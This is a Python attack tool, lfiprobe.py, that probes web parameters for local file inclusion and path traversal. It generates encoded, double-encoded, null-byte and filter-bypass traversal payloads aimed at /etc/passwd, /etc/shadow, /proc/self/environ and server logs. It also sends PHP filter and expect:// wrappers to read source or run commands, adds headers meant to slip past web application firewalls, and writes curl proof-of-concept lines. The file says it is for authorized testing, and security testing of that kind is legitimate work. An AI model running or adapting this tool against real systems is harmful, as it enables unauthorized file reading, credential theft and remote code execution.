#!/usr/bin/env python3
"""
lfiprobe.py — Local File Inclusion / Path Traversal Prober
===========================================================
Probes URL parameters for Local File Inclusion (LFI) and path traversal
vulnerabilities using six detection layers:

  1. Direct traversal    — ../../../../etc/passwd
  2. Encoded traversal   — ..%2F..%2F..%2Fetc%2Fpasswd
  3. Double-encoded      — ..%252F..%252F..%252Fetc%252Fpasswd
  4. Null-byte bypass    — ../../../../etc/passwd%00
  5. Filter bypass       — ....//....//....//etc/passwd
  6. PHP wrapper probes  — php://filter/convert.base64-encode/resource=index.php
  7. Windows paths       — ..\\..\\..\\windows\\win.ini

Reads input from jsreaper.py (--js) or paramfuzz.py (--params) output.
Chains cleanly into nuclei-harvest.py via unified schema_version=5 output.

Usage:
  python3 lfiprobe.py --js js-findings.json --domain target.com
  python3 lfiprobe.py --params params.json  --domain target.com
  python3 lfiprobe.py --url "https://target.com/file?path=index" --output lfi.json

For authorized penetration testing and bug bounty research only.
"""

import argparse
import asyncio
import hashlib
import json
import logging
import os
import re
import sys
import time
from dataclasses import dataclass, field
from datetime import datetime, timezone
from pathlib import Path
from typing import Optional
from urllib.parse import urlparse, parse_qs, urlunparse

log = logging.getLogger("lfiprobe")

try:
    import httpx
    HAS_HTTPX = True
except ImportError:
    HAS_HTTPX = False

UA = "Mozilla/5.0 (compatible; LFIProbe/1.0)"

# ─────────────────────────────────────────────────────────────────────────────
# Target Files & Confirmation Signatures
# ─────────────────────────────────────────────────────────────────────────────

# Files to attempt reading + regex to confirm successful read
LFI_TARGETS: list[tuple[str, re.Pattern, str]] = [
    # (path, confirmation_regex, os_hint)
    ("/etc/passwd",
     re.compile(r"root:[x*]:0:0", re.MULTILINE),
     "linux"),
    ("/etc/shadow",
     re.compile(r"root:\$[0-9a-z$]+", re.MULTILINE | re.IGNORECASE),
     "linux"),
    ("/etc/hosts",
     re.compile(r"127\.0\.0\.1\s+localhost", re.MULTILINE),
     "linux"),
    ("/proc/self/environ",
     re.compile(r"(PATH=|HOME=|USER=)", re.MULTILINE),
     "linux"),
    ("/proc/self/cmdline",
     re.compile(r"(python|php|node|java|ruby|perl|nginx|apache)", re.IGNORECASE),
     "linux"),
    ("/var/log/apache2/access.log",
     re.compile(r'"(GET|POST) /', re.MULTILINE),
     "linux"),
    ("/var/log/nginx/access.log",
     re.compile(r'"(GET|POST) /', re.MULTILINE),
     "linux"),
    ("/windows/win.ini",
     re.compile(r"\[fonts\]", re.IGNORECASE),
     "windows"),
    ("/windows/system32/drivers/etc/hosts",
     re.compile(r"127\.0\.0\.1", re.MULTILINE),
     "windows"),
    ("C:\\windows\\win.ini",
     re.compile(r"\[fonts\]", re.IGNORECASE),
     "windows"),
]

# PHP wrappers for confirming PHP LFI
PHP_WRAPPERS: list[tuple[str, str, str]] = [
    ("php://filter/convert.base64-encode/resource=index.php",
     "base64_php", "base64 encoded PHP source"),
    ("php://filter/convert.base64-encode/resource=config.php",
     "base64_php_config", "base64 encoded config"),
    ("php://filter/read=string.toupper/resource=index.php",
     "toupper_php", "uppercased PHP source"),
    ("data://text/plain;base64,SSBhbSBhIHRlc3Q=",
     "data_uri", "data URI execution"),
    ("expect://id",
     "expect_rce", "RCE via expect wrapper"),
]


# ─────────────────────────────────────────────────────────────────────────────
# Payload Generation
# ─────────────────────────────────────────────────────────────────────────────

def _make_traversal_payloads(target_file: str, depth: int = 8) -> list[tuple[str, str]]:
    """
    Generate all traversal variants for a target file path.
    Returns list of (payload, technique_name) tuples.
    """
    payloads: list[tuple[str, str]] = []
    is_windows = target_file.startswith("C:\\") or "win.ini" in target_file

    for d in range(2, depth + 1):
        prefix_unix    = "../" * d
        prefix_win     = "..\\" * d
        prefix_enc     = "../".join(["..%2F"] * d).rstrip() + "%2F"
        prefix_denc    = "../".join(["..%252F"] * d).rstrip() + "%252F"
        prefix_bypass  = "....//".join(["....//"] * d)

        if is_windows:
            payloads += [
                (prefix_win   + target_file,   f"win_direct_d{d}"),
                (prefix_unix  + target_file,   f"unix_direct_d{d}"),
            ]
        else:
            payloads += [
                (prefix_unix  + target_file,               f"unix_direct_d{d}"),
                (prefix_enc   + target_file,               f"url_encoded_d{d}"),
                (prefix_denc  + target_file,               f"double_encoded_d{d}"),
                (prefix_bypass + target_file,              f"filter_bypass_d{d}"),
                (prefix_unix  + target_file + "%00",       f"null_byte_d{d}"),
                (prefix_unix  + target_file + "%00.jpg",   f"null_ext_d{d}"),
                (prefix_unix  + target_file.lstrip("/"),   f"no_leading_slash_d{d}"),
            ]

    return payloads


# ─────────────────────────────────────────────────────────────────────────────
# Finding Schema
# ─────────────────────────────────────────────────────────────────────────────

@dataclass
class LFIFinding:
    host:       str
    url:        str
    param:      str
    method:     str
    technique:  str
    payload:    str
    target_file:str
    evidence:   str
    is_php_wrapper: bool = False
    severity:   str = "HIGH"
    vuln_class: str = "LFI_PATH_TRAVERSAL"
    chain_tags: list[str] = field(default_factory=lambda: ["lfi","traversal","file-read"])

    def to_dict(self) -> dict:
        fid = hashlib.sha256(
            f"{self.host}|LFI|{self.url}|{self.param}|{self.target_file}".encode()
        ).hexdigest()[:12]
        return {
            "finding_id":  fid,
            "tool":        "lfiprobe",
            "host":        self.host,
            "url":         self.url,
            "vuln_class":  self.vuln_class,
            "severity":    self.severity,
            "title":       f"LFI/Path Traversal — {self.param} → {self.target_file}",
            "evidence":    self.evidence,
            "poc_curl": (
                f'curl -sk "{self.url}?{self.param}={self.payload}"'
            ),
            "chain_tags":  self.chain_tags,
            "technique":   self.technique,
            "payload":     self.payload,
            "target_file": self.target_file,
            "param":       self.param,
            "method":      self.method,
        }


# ─────────────────────────────────────────────────────────────────────────────
# HTTP
# ─────────────────────────────────────────────────────────────────────────────

def _waf_bypass_headers() -> dict:
    raw = os.environ.get("BB_WAF_BYPASS_HEADERS","").strip()
    if not raw:
        return {}
    try:
        d = json.loads(raw)
        return {str(k):str(v) for k,v in d.items()} if isinstance(d,dict) else {}
    except Exception:
        return {}


async def _fetch(
    client: "httpx.AsyncClient",
    method: str,
    url:    str,
    params: Optional[dict] = None,
    data:   Optional[dict] = None,
    timeout: float = 15.0,
) -> tuple[Optional[int], str]:
    try:
        if method.upper() == "GET":
            r = await client.get(url, params=params, timeout=timeout)
        else:
            r = await client.post(url, data=data, timeout=timeout)
        return r.status_code, r.text[:10000]
    except Exception as e:
        log.debug(f"[fetch] {url}: {e}")
        return None, ""


# ─────────────────────────────────────────────────────────────────────────────
# Parameter priority filter
# ─────────────────────────────────────────────────────────────────────────────

# Parameters likely to be file-path related — probe these first
_PATH_PARAM_KEYWORDS = [
    "file", "path", "page", "include", "load", "template", "doc",
    "document", "view", "dir", "folder", "config", "read", "source",
    "asset", "content", "resource", "show", "display", "img", "image",
    "pdf", "module", "component", "require", "import", "lang", "locale",
    "theme", "layout", "script", "style", "tpl", "tmpl",
]

def _param_priority(param_name: str) -> int:
    name = param_name.lower()
    for kw in _PATH_PARAM_KEYWORDS:
        if kw in name:
            return 10
    return 0


# ─────────────────────────────────────────────────────────────────────────────
# Core Probe Engine
# ─────────────────────────────────────────────────────────────────────────────

async def _probe_param(
    client:      "httpx.AsyncClient",
    base_url:    str,
    param:       str,
    orig_value:  str,
    method:      str,
    max_depth:   int,
) -> list[LFIFinding]:
    """Probe a single parameter for LFI/traversal."""
    findings = []
    host     = urlparse(base_url).hostname or base_url
    found    = False

    for target_file, confirm_re, _os_hint in LFI_TARGETS:
        if found:
            break
        payloads = _make_traversal_payloads(target_file, depth=max_depth)
        for payload, technique in payloads:
            if found:
                break
            pval = payload
            if method.upper() == "GET":
                status, body = await _fetch(client, "GET", base_url, params={param: pval})
            else:
                status, body = await _fetch(client, "POST", base_url, data={param: pval})

            if not body:
                continue

            m = confirm_re.search(body)
            if m:
                snippet = body[max(0,m.start()-20):m.end()+80].strip()[:300]
                log.info(f"[lfi] {base_url} param={param!r} file={target_file!r}")
                findings.append(LFIFinding(
                    host=host, url=base_url, param=param, method=method,
                    technique=technique, payload=pval,
                    target_file=target_file, evidence=snippet,
                    severity="CRITICAL" if "passwd" in target_file or "shadow" in target_file
                             else "HIGH",
                    chain_tags=["lfi","traversal","file-read",
                                "rce" if "environ" in target_file else "disclosure"],
                ))
                found = True

    # PHP wrapper probes (only if no traversal hit yet, and PHP suspected)
    if not found:
        for wrapper, technique, desc in PHP_WRAPPERS:
            if method.upper() == "GET":
                _, body = await _fetch(client, "GET", base_url, params={param: wrapper})
            else:
                _, body = await _fetch(client, "POST", base_url, data={param: wrapper})

            if not body:
                continue

            # PHP base64 wrapper confirmation
            if "base64" in technique:
                try:
                    import base64 as _b64
                    # Look for base64 block that decodes to something PHP-like
                    for chunk in re.findall(r'[A-Za-z0-9+/]{60,}={0,2}', body):
                        decoded = _b64.b64decode(chunk + "==").decode(errors="ignore")
                        if "<?php" in decoded.lower() or "<?=" in decoded:
                            log.info(f"[lfi:php] {base_url} param={param!r} php_source_read")
                            findings.append(LFIFinding(
                                host=host, url=base_url, param=param, method=method,
                                technique=technique, payload=wrapper,
                                target_file="PHP source via filter",
                                evidence=decoded[:300],
                                is_php_wrapper=True,
                                severity="CRITICAL",
                                chain_tags=["lfi","php-wrapper","source-disclosure","rce"],
                            ))
                            found = True
                            break
                except Exception:
                    pass
            elif "expect" in technique:
                # RCE via expect wrapper: look for uid/gid output
                if re.search(r"uid=\d+|gid=\d+", body):
                    findings.append(LFIFinding(
                        host=host, url=base_url, param=param, method=method,
                        technique="expect_rce", payload=wrapper,
                        target_file="RCE via PHP expect://",
                        evidence=body[:200],
                        is_php_wrapper=True,
                        severity="CRITICAL",
                        chain_tags=["lfi","php-wrapper","rce","code-execution"],
                    ))
                    found = True

            if found:
                break

    return findings


async def scan(targets: list, max_depth: int, concurrency: int) -> list[LFIFinding]:
    findings: list[LFIFinding] = []
    sem = asyncio.Semaphore(concurrency)
    confirmed_hosts: set = set()

    headers = {"User-Agent": UA, **_waf_bypass_headers()}

    async with httpx.AsyncClient(
        verify=False, follow_redirects=True, timeout=15.0, headers=headers
    ) as client:

        async def _probe(t) -> None:
            host = urlparse(t["url"]).hostname or ""
            if host in confirmed_hosts:
                return
            async with sem:
                for param, orig_value in sorted(
                    t["params"].items(),
                    key=lambda x: _param_priority(x[0]),
                    reverse=True,
                ):
                    hits = await _probe_param(client, t["url"], param, orig_value,
                                              t.get("method","GET"), max_depth)
                    if hits:
                        findings.extend(hits)
                        confirmed_hosts.add(host)
                        return

        await asyncio.gather(*[_probe(t) for t in targets])

    return findings


# ─────────────────────────────────────────────────────────────────────────────
# Input Loaders
# ─────────────────────────────────────────────────────────────────────────────

def _load_targets(js: str=None, params: str=None, url: str=None, urls: str=None) -> list:
    targets = []
    def _add(u, p, m="GET"):
        if u and p:
            targets.append({"url": u.split("?")[0], "params": p, "method": m})

    if js:
        try:
            data = json.loads(Path(js).read_text())
            for ep in data.get("endpoints", []):
                params_list = ep.get("params", ep.get("parameters", []))
                p = {}
                for item in params_list:
                    if isinstance(item, str):      p[item] = "1"
                    elif isinstance(item, dict):   p[item.get("name","x")] = item.get("value","1")
                _add(ep.get("url",""), p)
        except Exception as e:
            log.warning(f"Cannot read {js}: {e}")

    if params:
        try:
            data = json.loads(Path(params).read_text())
            for f in data.get("findings", []):
                u = f.get("url","")
                p = f.get("param", f.get("parameter",""))
                if u and p:
                    _add(u.split("?")[0], {p: "1"}, f.get("method","GET"))
        except Exception as e:
            log.warning(f"Cannot read {params}: {e}")

    for u in ([url] if url else []) + (Path(urls).read_text().splitlines() if urls else []):
        u = u.strip()
        if not u:
            continue
        parsed = urlparse(u)
        if parsed.query:
            qs = parse_qs(parsed.query, keep_blank_values=True)
            _add(urlunparse(parsed._replace(query="",fragment="")),
                 {k: v[0] for k,v in qs.items()})
        else:
            _add(u, {"file":"index","path":"index","page":"home"})

    return targets


# ─────────────────────────────────────────────────────────────────────────────
# CLI
# ─────────────────────────────────────────────────────────────────────────────

def main() -> None:
    if not HAS_HTTPX:
        print("[!] httpx required: pip install httpx --break-system-packages")
        sys.exit(1)

    parser = argparse.ArgumentParser(
        prog="lfiprobe.py",
        description="LFI / Path Traversal Prober",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python3 lfiprobe.py --js js-findings.json --domain target.com
  python3 lfiprobe.py --params params.json --domain target.com --output lfi.json
  python3 lfiprobe.py --url "https://target.com/view?file=about" --output lfi.json
  python3 lfiprobe.py --urls urls.txt --max-depth 10 --output lfi.json
""",
    )
    parser.add_argument("--js",       help="jsreaper.py output JSON")
    parser.add_argument("--params",   help="paramfuzz.py output JSON")
    parser.add_argument("--url",      help="Single URL to probe")
    parser.add_argument("--urls",     help="File of URLs")
    parser.add_argument("--domain",   default="")
    parser.add_argument("--output","-o", default="lfi-findings.json")
    parser.add_argument("--max-depth", type=int, default=8,
                        help="Maximum traversal depth (default: 8)")
    parser.add_argument("--concurrency", type=int, default=5)
    parser.add_argument("--verbose","-v", action="store_true")
    args = parser.parse_args()

    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.INFO,
        format="%(asctime)s %(message)s", datefmt="%H:%M:%S",
    )

    targets = _load_targets(args.js, args.params, args.url, args.urls)
    if not targets:
        print("[!] No targets. Provide --js, --params, --url, or --urls.")
        sys.exit(1)

    log.info(f"[lfiprobe] {len(targets)} targets, max_depth={args.max_depth}")
    findings = asyncio.run(scan(targets, args.max_depth, args.concurrency))

    output = {
        "schema_version": 5,
        "tool":           "lfiprobe",
        "domain":         args.domain,
        "scan_ts":        datetime.now(timezone.utc).isoformat(),
        "targets_probed": len(targets),
        "findings":       [f.to_dict() for f in findings],
    }
    Path(args.output).write_text(json.dumps(output, indent=2))
    print(f"\n[lfiprobe] {len(findings)} LFI finding(s) → {args.output}")
    for f in findings:
        print(f"  [{f.severity}] {f.url} param={f.param!r} → {f.target_file} ({f.technique})")


if __name__ == "__main__":
    main()
